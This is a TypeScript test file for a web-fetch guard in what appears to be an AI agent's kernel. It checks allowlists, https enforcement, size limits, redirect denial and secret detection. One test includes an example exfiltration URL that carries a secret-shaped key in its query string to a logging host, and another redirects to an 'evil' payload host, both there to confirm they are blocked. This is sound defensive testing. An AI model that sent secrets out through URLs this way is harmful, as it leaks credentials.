import { describe, it, expect } from "vitest";
import { mkdirSync, writeFileSync } from "node:fs";
import { dirname } from "node:path";
import { readLedger } from "../src/kernel/control/ledger.js";
import { webAllowlistPath } from "../src/kernel/control/paths.js";
import { isFenced } from "../src/kernel/agent/quarantine.js";
import {
  MAX_FETCH_BYTES,
  governedWebFetch,
  WebFetchDeniedError,
} from "../src/kernel/web/fetch.js";
import { hostAllowed } from "../src/kernel/web/allowlist.js";

const NOW = "2026-07-12T00:00:00.000Z";

function seedAllowlist(allow: string[]): void {
  const p = webAllowlistPath();
  mkdirSync(dirname(p), { recursive: true });
  writeFileSync(p, JSON.stringify({ allow }, null, 2));
}

function fakeResponse(
  status: number,
  body: string,
  headers: Record<string, string> = {},
): Response {
  const bytes = new TextEncoder().encode(body);
  const stream = new ReadableStream<Uint8Array>({
    start(controller) {
      controller.enqueue(bytes);
      controller.close();
    },
  });
  const lowered = Object.fromEntries(
    Object.entries(headers).map(([k, v]) => [k.toLowerCase(), v]),
  );
  return {
    status,
    headers: { get: (k: string) => lowered[k.toLowerCase()] ?? null } as unknown as Headers,
    body: stream,
  } as unknown as Response;
}

async function expectDenied(
  promise: Promise<unknown>,
  reason: string,
): Promise<void> {
  await expect(promise).rejects.toBeInstanceOf(WebFetchDeniedError);
  try {
    await promise;
  } catch (e) {
    expect((e as WebFetchDeniedError).reason).toBe(reason);
  }
  const denials = readLedger().filter((e) => e.type === "web-fetch-denied");
  expect(denials.length).toBeGreaterThan(0);
  expect((denials[denials.length - 1].payload as { reason?: string })?.reason).toBe(reason);
}

describe("hostAllowed", () => {
  it("matches a wildcard subdomain pattern", () => {
    expect(hostAllowed({ allow: ["*.docs.example.com"] }, "a.docs.example.com")).toBe(true);
  });

  it("rejects a host not covered by any pattern", () => {
    expect(hostAllowed({ allow: ["*.docs.example.com"] }, "evil.com")).toBe(false);
  });

  it("matches an exact host", () => {
    expect(hostAllowed({ allow: ["example.com"] }, "example.com")).toBe(true);
  });

  it("bare '*' is an open-web match-all; absent it still denies by default", () => {
    expect(hostAllowed({ allow: ["*"] }, "anything.example.org")).toBe(true);
    expect(hostAllowed({ allow: ["*"] }, "evil.com")).toBe(true);
    expect(hostAllowed({ allow: ["example.com"] }, "evil.com")).toBe(false);
  });
});

describe("governedWebFetch", () => {
  it("denies with reason=domain when the allowlist is empty", async () => {
    await expectDenied(
      governedWebFetch("https://x.com/page", NOW, { fetchImpl: async () => fakeResponse(200, "hi") }),
      "domain",
    );
  });

  it("denies with reason=scheme for a non-https URL", async () => {
    seedAllowlist(["x.com"]);
    await expectDenied(
      governedWebFetch("http://x.com/page", NOW, { fetchImpl: async () => fakeResponse(200, "hi") }),
      "scheme",
    );
  });

  it("denies with reason=size when the body exceeds MAX_FETCH_BYTES", async () => {
    seedAllowlist(["big.example.com"]);
    const oversized = "a".repeat(MAX_FETCH_BYTES + 1024);
    await expectDenied(
      governedWebFetch("https://big.example.com/page", NOW, {
        fetchImpl: async () => fakeResponse(200, oversized),
      }),
      "size",
    );
  });

  it("denies with reason=secret when the body contains secret-shaped content", async () => {
    seedAllowlist(["secrets.example.com"]);
    await expectDenied(
      governedWebFetch("https://secrets.example.com/page", NOW, {
        fetchImpl: async () => fakeResponse(200, "here is a key: sk-ABCDEFGH12345678"),
      }),
      "secret",
    );
  });

  it("denies with reason=domain when a redirect lands on a non-allowlisted host", async () => {
    seedAllowlist(["good.example.com"]);
    await expectDenied(
      governedWebFetch("https://good.example.com/start", NOW, {
        fetchImpl: async (input) => {
          const url = typeof input === "string" ? input : (input as URL).toString();
          if (url.includes("good.example.com")) {
            return fakeResponse(302, "", { location: "https://evil.example/payload" });
          }
          throw new Error(`test fetchImpl should never be called for ${url}`);
        },
      }),
      "domain",
    );
  });

  it("returns fenced content and ledgers success on the happy path", async () => {
    seedAllowlist(["docs.example.com"]);
    const result = await governedWebFetch("https://docs.example.com/page", NOW, {
      fetchImpl: async () => fakeResponse(200, "hello world, this is clean content"),
    });
    expect(isFenced(result.fenced)).toBe(true);
    expect(result.fenced).toContain("hello world, this is clean content");
    expect(result.host).toBe("docs.example.com");
    const successes = readLedger().filter((e) => e.type === "web-fetch");
    expect(successes).toHaveLength(1);
    expect((successes[0].payload as { host?: string })?.host).toBe("docs.example.com");
  });

  // M4 — the OUTBOUND url is an egress channel: a secret in the query string
  // exfiltrates to an allowlisted host. Must be denied BEFORE the request, and
  // fetchImpl must never be called.
  it("denies with reason=secret when the URL itself carries a secret (never contacts the host)", async () => {
    seedAllowlist(["logger.example.com"]);
    let contacted = false;
    await expectDenied(
      governedWebFetch("https://logger.example.com/collect?k=sk-ABCDEFGH12345678", NOW, {
        fetchImpl: async () => { contacted = true; return fakeResponse(200, "ok"); },
      }),
      "secret",
    );
    expect(contacted).toBe(false);
  });

  // M3 — a network failure (abort/timeout/reset) must NOT be mislabelled as a
  // size violation. Only a real RangeError from the cap is reason=size.
  it("denies with reason=network (not size) when the body read fails with a non-RangeError", async () => {
    seedAllowlist(["flaky.example.com"]);
    await expectDenied(
      governedWebFetch("https://flaky.example.com/page", NOW, {
        fetchImpl: async () => ({
          status: 200,
          headers: { get: () => null },
          body: { getReader: () => ({ read: async () => { throw new Error("ECONNRESET"); }, cancel: async () => {} }) },
          text: async () => { throw new Error("ECONNRESET"); },
        } as unknown as Response),
      }),
      "network",
    );
  });
});
